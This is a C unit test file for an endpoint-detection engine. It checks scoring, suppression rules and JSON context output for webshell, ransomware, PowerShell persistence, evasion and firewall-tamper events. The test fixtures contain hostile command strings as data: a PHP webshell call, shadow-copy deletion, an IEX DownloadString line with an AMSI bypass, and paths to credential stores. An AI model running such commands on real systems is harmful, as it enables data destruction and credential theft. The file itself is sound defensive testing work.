           "-File \"C:\\Program Files\\FDSecurity\\windows_isolate_host.ps1\" -Action Observe");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "sensor=scriptblock provider=Microsoft-Windows-PowerShell "
           "ProcessRecord($__cmdletization_methodInvocationInfo, $__cmdletization_PassThru)");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "webshell_ast_token_semantic") == NULL);

  init(&r);
  r.type = EDR_EVENT_SCRIPT_BASH;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "php");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "/var/www/html/shell.php");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s", "passthru($_GET['c']);");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "webshell_ast_token_semantic") != NULL);
}

static void test_conditional_suppression_helper_matches_and_guards(void) {
  char reason[96] = "";
  int drop = 0;
  EdrBehaviorRecord r;

  test_setenv("EDR_DETECTION_SUPPRESSION_RULES",
              "agent_decision_v1\x1f" "ECAgent.exe\x1f" "downgrade\x1f"
              "tier2_ecagent_key3db\x1f"
              "\\sangfor\\\x1d\\mozilla\\firefox\\profiles\\\x1d\\key3.db");

  /* Matching type=6 FileRead & type=11 FileWrite for ECAgent.exe -> key3.db */
  init(&r);
  r.type = EDR_EVENT_FILE_READ;
  r.priority = 2u;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "ECAgent.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s",
           "C:\\Program Files (x86)\\Sangfor\\SSL\\ECAgent\\ECAgent.exe");
  snprintf(r.file_path, sizeof(r.file_path), "%s",
           "C:\\Users\\testpc\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\gjersxdt.default\\key3.db");
  assert(edr_detection_decision_matches_conditional_suppression(
             &r, reason, sizeof(reason), &drop) == 1);
  assert(strcmp(reason, "tier2_ecagent_key3db") == 0);
  assert(drop == 0);

  r.type = EDR_EVENT_FILE_WRITE;
  assert(edr_detection_decision_matches_conditional_suppression(&r, NULL, 0u, NULL) == 1);

  /* Non-ECAgent process accessing key3.db must NOT match. */
  snprintf(r.process_name, sizeof(r.process_name), "%s", "python.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Python312\\python.exe");
  assert(edr_detection_decision_matches_conditional_suppression(&r, NULL, 0u, NULL) == 0);

  /* ECAgent accessing lsass.dmp or Login Data must NOT match. */
  snprintf(r.process_name, sizeof(r.process_name), "%s", "ECAgent.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s",
           "C:\\Program Files (x86)\\Sangfor\\SSL\\ECAgent\\ECAgent.exe");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Temp\\lsass.dmp");
  assert(edr_detection_decision_matches_conditional_suppression(&r, NULL, 0u, NULL) == 0);
  snprintf(r.file_path, sizeof(r.file_path), "%s",
           "C:\\Users\\testpc\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data");
  assert(edr_detection_decision_matches_conditional_suppression(&r, NULL, 0u, NULL) == 0);

  /* P0 priority or revoked cert ancestor vetoes helper match. */
  snprintf(r.file_path, sizeof(r.file_path), "%s",
           "C:\\Users\\testpc\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\gjersxdt.default\\key3.db");
  r.priority = 0u;
  assert(edr_detection_decision_matches_conditional_suppression(&r, NULL, 0u, NULL) == 0);
  r.priority = 2u;
  r.cert_revoked_ancestor = 1u;
  assert(edr_detection_decision_matches_conditional_suppression(&r, NULL, 0u, NULL) == 0);

  test_unsetenv("EDR_DETECTION_SUPPRESSION_RULES");
}

static void test_builtin_powershell_manifest_persistence_and_versioned_suppression(void) {
  const char *rules =
      "agent_decision_v1\037powershell.exe\037downgrade\037builtin_ps_module_manifest_downgrade\037"
      "\\windows\\system32\\windowspowershell\\v1.0\\modules\\microsoft.powershell.\035.psd1\037"
      "invoke-expression\035downloadstring";
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", rules);

  /* 1. Built-in System32 Management.psd1 AMSI load with dotted version suffix is suppressed. */
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.source_completeness, sizeof(r.source_completeness), "%s", "COMPLETE");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "powershell.exe_10.0.26100.9949");
  snprintf(r.file_path, sizeof(r.file_path), "%s",
           "C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\Modules\\"
           "Microsoft.PowerShell.Management\\Microsoft.PowerShell.Management.psd1");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "sensor=amsi provider=Microsoft-Antimalware-Scan-Interface "
           "FunctionsToExport = @('Start-Process', 'New-Service', 'Set-ItemProperty')");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.persistence_change);
  assert(d.suppress);
  assert(strstr(d.reason, "persistence_change_indicator") == NULL);
  assert(strstr(d.reason, "conditional_suppression") != NULL);

  /* 2. Reject spoofed non-numeric suffixes, path traversal, evil prefix, and non-PS types. */
  const char *bad_names[] = {
      "powershell.exe_evil", "powershell.exe_", "powershell.exe_10.", "evilpowershell.exe"
  };
  for (size_t i = 0; i < sizeof(bad_names) / sizeof(bad_names[0]); i++) {
    EdrBehaviorRecord b;
    EdrDetectionDecision bd;
    init(&b);
    b.type = EDR_EVENT_SCRIPT_POWERSHELL;
    snprintf(b.source_completeness, sizeof(b.source_completeness), "%s", "COMPLETE");
    snprintf(b.process_name, sizeof(b.process_name), "%s", bad_names[i]);
    snprintf(b.file_path, sizeof(b.file_path), "%s",
             "C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\Modules\\"
             "Microsoft.PowerShell.Management\\Microsoft.PowerShell.Management.psd1");
    snprintf(b.script_snippet, sizeof(b.script_snippet), "%s", "sensor=amsi module=ok");
    edr_detection_decision_evaluate(&b, &bd);
    assert(!bd.suppress);
  }
  EdrBehaviorRecord non_ps;
  EdrDetectionDecision non_ps_d;
  init(&non_ps);
  non_ps.type = EDR_EVENT_PROCESS_CREATE;
  snprintf(non_ps.source_completeness, sizeof(non_ps.source_completeness), "%s", "COMPLETE");
  snprintf(non_ps.process_name, sizeof(non_ps.process_name), "%s", "powershell.exe_10.0.26100.9949");
  snprintf(non_ps.cmdline, sizeof(non_ps.cmdline), "%s",
           "\\windows\\system32\\windowspowershell\\v1.0\\modules\\microsoft.powershell.test.psd1");
  edr_detection_decision_evaluate(&non_ps, &non_ps_d);
  assert(strstr(non_ps_d.reason, "conditional_suppression") == NULL);

  /* 3. Tampered manifest or non-empty cmdline still preserves persistence_change and is NOT suppressed. */
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.source_completeness, sizeof(r.source_completeness), "%s", "COMPLETE");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "powershell.exe_10.0.26100.9949");
  snprintf(r.file_path, sizeof(r.file_path), "%s",
           "C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\Modules\\"
           "Microsoft.PowerShell.Management\\Microsoft.PowerShell.Management.psd1");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "sensor=amsi New-Service -Name Backdoor; Invoke-Expression $x");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.persistence_change);
  assert(!d.suppress);

  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.source_completeness, sizeof(r.source_completeness), "%s", "COMPLETE");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "powershell.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "powershell.exe -Command \"New-Service -Name Evil\"");
  snprintf(r.file_path, sizeof(r.file_path), "%s",
           "C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\Modules\\"
           "Microsoft.PowerShell.Management\\Microsoft.PowerShell.Management.psd1");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s", "sensor=amsi New-Service");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.persistence_change);
  assert(!d.suppress);

  test_unsetenv("EDR_DETECTION_SUPPRESSION_RULES");
}

static void test_ransom_recovery_requires_dangerous_args(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PROCESS_CREATE;
  r.pid = 7722u;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "vssadmin.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "vssadmin.exe list shadows");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "ransom_recovery_tamper") == NULL);
  assert(strstr(r.detection_context, "\"ransom_recovery_tamper\":true") == NULL);
}

static void test_ransom_single_counter_does_not_emit_burst(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_FILE_WRITE;
  r.pid = 7723u;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "sync_update.exe");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Users\\alice\\Documents\\report.docx");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s", "ransom_counter=1 file_rate=10 ext_burst=0 dir_burst=0 content_entropy=0 content_sample_bytes=0");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "ransom_file_burst") == NULL);
  assert(strstr(r.detection_context, "\"ransom_behavior\":true") == NULL);
}

static void test_ransom_recovery_plus_file_burst_still_alerts(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_FILE_WRITE;
  r.pid = 7724u;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "vssadmin.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "vssadmin.exe delete shadows /all /quiet");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Users\\alice\\Documents\\invoice.locked");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s", "file_rate=30 ext_burst=9 dir_burst=2");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "ransom_recovery_tamper") != NULL);
  assert(strstr(d.reason, "ransom_behavior_counter") != NULL);
  assert(strstr(r.detection_context, "\"ransom_recovery_tamper\":true") != NULL);
  assert(strstr(r.detection_context, "\"ransom_behavior\":true") != NULL);
  assert(strstr(r.detection_context, "ENCRYPTION_CONFIRMED") == NULL);
}

static void test_ransom_control_threshold_context(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  test_setenv("EDR_RANSOM_CHAIN_CANDIDATE_SCORE", "45");
  test_setenv("EDR_RANSOM_CHAIN_P0_SCORE", "65");
  test_setenv("EDR_RANSOM_NOTE_MIN_FILES", "3");
  test_setenv("EDR_RANSOM_NOTE_WINDOW_S", "600");
  r.type = EDR_EVENT_FILE_WRITE;
  r.pid = 9910u;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "sync_update.exe");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Users\\alice\\Documents\\HOW_TO_RESTORE.txt");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "ransom_note_count=3 ransom_note_burst=1");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(strstr(d.reason, "ransom_note_burst") != NULL);
  assert(strstr(r.detection_context, "\"ransom_control\"") != NULL);
  assert(strstr(r.detection_context, "\"version\":\"ransom-control-v3\"") != NULL);
  assert(strstr(r.detection_context, "\"note_count\":3") != NULL);
  assert(strstr(r.detection_context, "\"note_min_files\":3") != NULL);
  assert(strstr(r.detection_context, "\"note_window_s\":600") != NULL);
  assert(strstr(r.detection_context, "\"candidate_score\":45") != NULL);
  assert(strstr(r.detection_context, "\"p0_score\":65") != NULL);
  assert(strstr(r.detection_context, "\"direct_emit_single_note\":false") != NULL);
  test_unsetenv("EDR_RANSOM_CHAIN_CANDIDATE_SCORE");
  test_unsetenv("EDR_RANSOM_CHAIN_P0_SCORE");
  test_unsetenv("EDR_RANSOM_NOTE_MIN_FILES");
  test_unsetenv("EDR_RANSOM_NOTE_WINDOW_S");
}

static void test_detection_context_preserves_long_fields_below_total_limit(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  cJSON *root;
  cJSON *object;
  cJSON *value;

  init(&r);
  fill_ascii(r.file_path, sizeof(r.file_path), 'p', 600u);
  edr_detection_decision_evaluate(&r, &d);
  root = parse_context(&r);
  object = context_object(root, "file", NULL);
  value = cJSON_GetObjectItemCaseSensitive(object, "path");
  assert(cJSON_IsString(value) && strcmp(value->valuestring, r.file_path) == 0);
  assert(cJSON_GetObjectItemCaseSensitive(root, "omitted_fields") == NULL);
  cJSON_Delete(root);

  init(&r);
  fill_ascii(r.cmdline, sizeof(r.cmdline), 'c', 700u);
  r.cmdline[100] = '\n';
  r.cmdline[200] = '\t';
  r.cmdline[300] = '"';
  r.cmdline[400] = '\\';
  edr_detection_decision_evaluate(&r, &d);
  root = parse_context(&r);
  object = context_object(root, "process", NULL);
  value = cJSON_GetObjectItemCaseSensitive(object, "cmdline");
  assert(cJSON_IsString(value) && strcmp(value->valuestring, r.cmdline) == 0);
  assert(cJSON_GetObjectItemCaseSensitive(root, "omitted_fields") == NULL);
  cJSON_Delete(root);

  init(&r);
  fill_ascii(r.reg_value_data, sizeof(r.reg_value_data), 'r', 700u);
  edr_detection_decision_evaluate(&r, &d);
  root = parse_context(&r);
  object = context_object(root, "registry", NULL);
  value = cJSON_GetObjectItemCaseSensitive(object, "value_data");
  assert(cJSON_IsString(value) && strcmp(value->valuestring, r.reg_value_data) == 0);
  assert(cJSON_GetObjectItemCaseSensitive(root, "omitted_fields") == NULL);
  cJSON_Delete(root);

  init(&r);
  fill_ascii(r.pmfe_snapshot, sizeof(r.pmfe_snapshot), 'm', 450u);
  edr_detection_decision_evaluate(&r, &d);
  root = parse_context(&r);
  object = context_object(root, "engine_evidence", NULL);
  value = cJSON_GetObjectItemCaseSensitive(object, "pmfe_snapshot");
  assert(cJSON_IsString(value) && strcmp(value->valuestring, r.pmfe_snapshot) == 0);
  assert(cJSON_GetObjectItemCaseSensitive(root, "omitted_fields") == NULL);
  cJSON_Delete(root);
}

static void test_detection_context_preserves_multibyte_field(void) {
  static const char glyph[] = "\xe6\xb5\x8b";
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  size_t used = 0u;
  while (used + sizeof(glyph) - 1u <= 600u) {
    memcpy(r.file_path + used, glyph, sizeof(glyph) - 1u);
    used += sizeof(glyph) - 1u;
  }
  r.file_path[used] = '\0';
  edr_detection_decision_evaluate(&r, &d);
  cJSON *root = parse_context(&r);
  cJSON *file = context_object(root, "file", NULL);
  cJSON *path = cJSON_GetObjectItemCaseSensitive(file, "path");
  assert(cJSON_IsString(path) && strcmp(path->valuestring, r.file_path) == 0);
  assert(cJSON_GetObjectItemCaseSensitive(root, "omitted_fields") == NULL);
  cJSON_Delete(root);
}

static void test_detection_context_escape_round_trip(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  const char input[] = "c:\\lab\\\"quoted\"\t\r\n\x01\x1f\xe6\xb5\x8b\xf0\x9f\x90\xbe";
  memcpy(r.cmdline, input, sizeof(input));
  edr_detection_decision_evaluate(&r, &d);
  cJSON *root = parse_context(&r);
  cJSON *process = context_object(root, "process", NULL);
  cJSON *cmd = cJSON_GetObjectItemCaseSensitive(process, "cmdline");
  assert(cJSON_IsString(cmd) && strcmp(cmd->valuestring, input) == 0);
  assert(!strcmp(r.cmdline, input));
  assert(strstr(r.detection_context, "\\u0009\\u000d\\u000a\\u0001\\u001f") != NULL);
  cJSON_Delete(root);
}

static void test_detection_context_invalid_utf8_is_explicitly_omitted(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  memcpy(r.source_truncated_fields, "source.cmdline", sizeof("source.cmdline"));
  memcpy(r.file_path, "valid-prefix-", sizeof("valid-prefix-") - 1u);
  r.file_path[sizeof("valid-prefix-") - 1u] = (char)0xc3;
  r.file_path[sizeof("valid-prefix-")] = '(';
  r.file_path[sizeof("valid-prefix-") + 1u] = '\0';
  char original[sizeof(r.file_path)];
  memcpy(original, r.file_path, sizeof(original));
  edr_detection_decision_evaluate(&r, &d);
  cJSON *root = parse_context(&r);
  cJSON *file = context_object(root, "file", NULL);
  assert(cJSON_GetObjectItemCaseSensitive(file, "path") == NULL);
  assert(omission_has(root, "file.path", "source.file_path", "invalid_utf8"));
  assert(cJSON_IsFalse(cJSON_GetObjectItemCaseSensitive(root, "evidence_complete")));
  assert(memcmp(r.file_path, original, sizeof(original)) == 0);
  assert(strcmp(r.source_truncated_fields, "source.cmdline") == 0);
  cJSON_Delete(root);
}

static void test_detection_context_worst_case_record_omits_whole_fields(void) {
  struct GuardedRecord {
    unsigned char before[32];
    EdrBehaviorRecord record;
    unsigned char after[32];
  } guarded;
  EdrDetectionDecision d;
  memset(&guarded, 0, sizeof(guarded));
  memset(guarded.before, 0xa5, sizeof(guarded.before));
  memset(guarded.after, 0x5a, sizeof(guarded.after));
  init(&guarded.record);
  EdrBehaviorRecord *r = &guarded.record;
  fill_ascii(r->cmdline, sizeof(r->cmdline), '\\', sizeof(r->cmdline) - 1u);
  fill_ascii(r->exe_path, sizeof(r->exe_path), '\\', sizeof(r->exe_path) - 1u);
  fill_ascii(r->file_path, sizeof(r->file_path), '\\', sizeof(r->file_path) - 1u);
  fill_ascii(r->file_old_path, sizeof(r->file_old_path), '\\', sizeof(r->file_old_path) - 1u);
  fill_ascii(r->reg_key_path, sizeof(r->reg_key_path), '\\', sizeof(r->reg_key_path) - 1u);
  fill_ascii(r->reg_value_name, sizeof(r->reg_value_name), 'n', sizeof(r->reg_value_name) - 1u);
  fill_ascii(r->reg_value_data, sizeof(r->reg_value_data), '\\', sizeof(r->reg_value_data) - 1u);
  fill_ascii(r->reg_old_value_data, sizeof(r->reg_old_value_data), '\\', sizeof(r->reg_old_value_data) - 1u);
  fill_ascii(r->script_snippet, sizeof(r->script_snippet), 's', sizeof(r->script_snippet) - 1u);
  fill_ascii(r->pmfe_snapshot, sizeof(r->pmfe_snapshot), 'm', sizeof(r->pmfe_snapshot) - 1u);
  memcpy(r->source_truncated_fields, "source.parent_path", sizeof("source.parent_path"));
  r->cert_revoked_ancestor = 0xa5u;
  snprintf(r->hostname, sizeof(r->hostname), "%s", "tail-sentinel");

  edr_detection_decision_evaluate(r, &d);
  assert(strlen(r->detection_context) < sizeof(r->detection_context));
  cJSON *root = parse_context(r);
  assert(cJSON_GetObjectItemCaseSensitive(root, "context_error") == NULL);
  assert(cJSON_IsArray(cJSON_GetObjectItemCaseSensitive(root, "omitted_fields")));
  assert(cJSON_IsObject(cJSON_GetObjectItemCaseSensitive(root, "omission_sources")));
  assert(cJSON_IsFalse(cJSON_GetObjectItemCaseSensitive(root, "evidence_complete")));
  assert(omission_has(root, "process.cmdline", "source.cmdline", "context_limit"));
  assert(omission_source_present(root, "source.exe_path"));
  assert(omission_source_present(root, "source.file_path"));
  assert(omission_source_present(root, "source.file_old_path"));
  assert(omission_source_present(root, "source.reg_value_data"));
  assert(omission_source_present(root, "source.reg_old_value_data"));
  assert(omission_source_present(root, "source.pmfe_snapshot"));
  assert(omission_source_present(root, "source.script_snippet"));
  assert(strcmp(r->source_truncated_fields, "source.parent_path") == 0);
  assert(r->cert_revoked_ancestor == 0xa5u);
  assert(strcmp(r->hostname, "tail-sentinel") == 0);
  for (size_t i = 0u; i < sizeof(guarded.before); i++) assert(guarded.before[i] == 0xa5u);
  for (size_t i = 0u; i < sizeof(guarded.after); i++) assert(guarded.after[i] == 0x5au);
  cJSON_Delete(root);
}

static void *CJSON_CDECL fail_cjson_malloc(size_t size) {
  (void)size;
  return NULL;
}

static void CJSON_CDECL fail_cjson_free(void *pointer) {
  free(pointer);
}

static void test_detection_context_allocation_failure_is_explicit(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  cJSON_Hooks hooks = {fail_cjson_malloc, fail_cjson_free};
  init(&r);
  r.pid = 4242u;
  fill_ascii(r.cmdline, sizeof(r.cmdline), 'x', sizeof(r.cmdline) - 1u);
  cJSON_InitHooks(&hooks);
  edr_detection_decision_evaluate(&r, &d);
  cJSON_InitHooks(NULL);
  cJSON *root = parse_context(&r);
  assert(cJSON_IsString(cJSON_GetObjectItemCaseSensitive(root, "context_error")));
  assert(cJSON_IsFalse(cJSON_GetObjectItemCaseSensitive(root, "evidence_complete")));
  cJSON *process = context_object(root, "process", NULL);
  cJSON *pid = cJSON_GetObjectItemCaseSensitive(process, "pid");
  assert(cJSON_IsNumber(pid) && pid->valueint == 4242);
  cJSON_Delete(root);
}

static void test_priority_is_not_detection_evidence(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.priority = 0u;
  snprintf(r.process_name, sizeof(r.process_name), "conhost.exe");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.event_quality_score == 20u);
  assert(strcmp(d.selection_action, "local_only") == 0);
  init(&r);
  r.priority = 0u;
  snprintf(r.process_name, sizeof(r.process_name), "powershell.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "powershell.exe -EncodedCommand TEST");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.event_quality_score == 52u);
  assert(strcmp(d.selection_action, "emit_context") == 0);
}

static void test_connection_scope_and_loopback_alert(void) {
  static const struct { const char *host; const char *scope; int remote; } cases[] = {
      {"127.0.0.1", "loopback", 0}, {"127.23.4.5", "loopback", 0},
      {"::1", "loopback", 0}, {"[::1]", "loopback", 0},
      {"::ffff:127.0.0.1", "loopback", 0}, {"localhost", "loopback", 0},
      {"10.2.3.4", "local_network", 1}, {"172.16.3.4", "local_network", 1},
      {"192.168.2.3", "local_network", 1}, {"fe80::1", "local_network", 1},
      {"fc00::12", "local_network", 1}, {"203.0.113.7", "external", 1},
      {"2001:db8::1", "external", 1}, {"", "unknown", 0},
      {"127.0.0.999", "unknown", 0}, {"localhost.invalid", "unknown", 0},
  };
  for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); ++i) {
    EdrBehaviorRecord r;
    EdrDetectionDecision d;
    init(&r);
    r.type = EDR_EVENT_NET_CONNECT;
    snprintf(r.process_name, sizeof(r.process_name), "powershell.exe");
    snprintf(r.net_dst, sizeof(r.net_dst), "%s", cases[i].host);
    r.net_dport = 443u;
    edr_detection_decision_evaluate(&r, &d);
    assert(d.has_remote == cases[i].remote);
    cJSON *root = parse_context(&r);
    const cJSON *scope = cJSON_GetObjectItemCaseSensitive(
        cJSON_GetObjectItemCaseSensitive(root, "signals"), "connection_scope");
    assert(cJSON_IsString(scope));
    assert(strcmp(scope->valuestring, cases[i].scope) == 0);
    cJSON_Delete(root);
    if (!cases[i].remote) {
      assert(d.event_quality_score < 50u);
      assert(strcmp(d.selection_action, "emit_alert") != 0);
    }
  }
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PROTOCOL_SHELLCODE;
  snprintf(r.net_dst, sizeof(r.net_dst), "127.0.0.1");
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "detector=yara rule=TestLoopbackAttack score=1.0 proto=smb2");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.has_remote);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
  assert(strstr(r.detection_context, "TestLoopbackAttack") != NULL);
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.process_name, sizeof(r.process_name), "powershell.exe");
  snprintf(r.parent_name, sizeof(r.parent_name), "winword.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "powershell.exe -EncodedCommand TEST");
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "sensor=scriptblock content=IEX DownloadString AmsiUtils amsiInitFailed");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.has_remote);
  assert(d.event_quality_score >= 85u);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
  assert(strstr(d.reason, "remote_fetch_intent") != NULL);
}

static void test_missing_write_target_never_inherits_writer(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  for (int limited = 0; limited <= 1; limited++) {
    for (int self = 0; self <= 1; self++) {
      init(&r);
      r.type = EDR_EVENT_FILE_WRITE;
      strcpy(r.exe_path, "C:\\apps\\writer.exe");
      if (self) strcpy(r.file_path, r.exe_path);
      if (limited) r.cmdline[0] = (char)0xff; /* force the validated JSON projection */
      edr_detection_decision_evaluate(&r, &d);
      cJSON *root = parse_context(&r);
      cJSON *actor = cJSON_GetObjectItemCaseSensitive(context_object(root, "process", NULL), "path");
      cJSON *target = cJSON_GetObjectItemCaseSensitive(context_object(root, "file", NULL), "path");
      assert(cJSON_IsString(actor) && !strcmp(actor->valuestring, r.exe_path));
      assert(cJSON_IsString(target) && !strcmp(target->valuestring, r.file_path));
      cJSON_Delete(root);
    }
  }
}

static void test_script_whitespace_padding_evasion_scoring(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;

  /* 1. Standalone 4104 script with script_ws_padding=1 (no IEX/LOLBin) -> emit_context */
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.process_name, sizeof(r.process_name), "customhost.exe");
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "source=eventlog_ps_4104 script_ws_padding=1 script_ws_pct=99 Write-Host ok");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(!d.suppress);
  assert(d.confidence >= 0.50f);
  assert(strcmp(d.selection_action, "emit_context") == 0);
  assert(strstr(d.reason, "script_whitespace_padding_evasion") != NULL);
  assert(strstr(d.signal_reasons, "script_whitespace_padding_evasion") != NULL);

  /* 2. Padded 4104 script with powershell.exe + IEX -> emit_alert + script_content forensics */
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.process_name, sizeof(r.process_name), "powershell.exe");
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "source=eventlog_ps_4104 script_ws_padding=1 script_ws_pct=99 IEX $payload");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(!d.suppress);
  assert(d.confidence >= 0.80f);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
  assert(strstr(d.reason, "script_whitespace_padding_evasion") != NULL);
  assert(strstr(r.detection_context, "\"script_content\"") != NULL);

  /* 3. Allowlisted path does not suppress a whitespace-padded evasion script */
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.process_name, sizeof(r.process_name), "tool.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "C:\\Program Files\\Vendor\\tool.exe");
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "source=eventlog_ps_4104 script_ws_padding=1 script_ws_pct=95 Write-Output hi");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.suppress);
  assert(strstr(d.reason, "allowlisted_path") == NULL);
  assert(strstr(d.reason, "script_whitespace_padding_evasion") != NULL);

  /* 4. Non-padded control (script_ws_padding=0) does not trigger padding evasion */
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "customhost.exe");
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "%s", "source=eventlog_ps_4104 script_ws_padding=0 script_ws_pct=12 Get-Date");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "script_whitespace_padding_evasion") == NULL);
  assert(d.confidence < 0.35f);
}

static void test_wfp_5447_tamper_and_semipublic_pmfe_signals(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;

  /* 1. Event 5447 WFP tamper cannot be suppressed even under allowlisted vendor path. */
  init(&r);
  r.type = EDR_EVENT_FIREWALL_RULE_CHANGE;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "tool.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Program Files\\Vendor\\tool.exe");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "source=eventlog_wfp_5447 change_type=Delete filter_name=EDR Outbound");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(!d.suppress);
  assert(d.confidence >= 0.80f);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
  assert(strstr(d.reason, "wfp_filter_tamper_blinding") != NULL);

  /* 2. Routine firewall rule change without eventlog_wfp_5447 does not trigger 5447 rule. */
  init(&r);
  r.type = EDR_EVENT_FIREWALL_RULE_CHANGE;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "netsh.exe");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "source=firewall_rule action=add name=AllowApp");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "wfp_filter_tamper_blinding") == NULL);

  /* 3. PMFE result serializes CoW, HW breakpoint, and sensitive handle counts. */
  init(&r);
  r.type = EDR_EVENT_PMFE_SCAN_RESULT;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "detector=pmfe pmfe_status=completed_suspicious pmfe_verdict=suspicious "
           "score=0.88 mitre=T1055");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "regions=6 private_exec=0 cow_dirty_image_pages=2 "
           "hw_breakpoint_threads=1 sensitive_handle_hits=3 ave_max_score=0.10");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(strstr(r.detection_context, "\"cow_dirty_image_pages\":2") != NULL);
  assert(strstr(r.detection_context, "\"hw_breakpoint_threads\":1") != NULL);
  assert(strstr(r.detection_context, "\"sensitive_handle_hits\":3") != NULL);
}

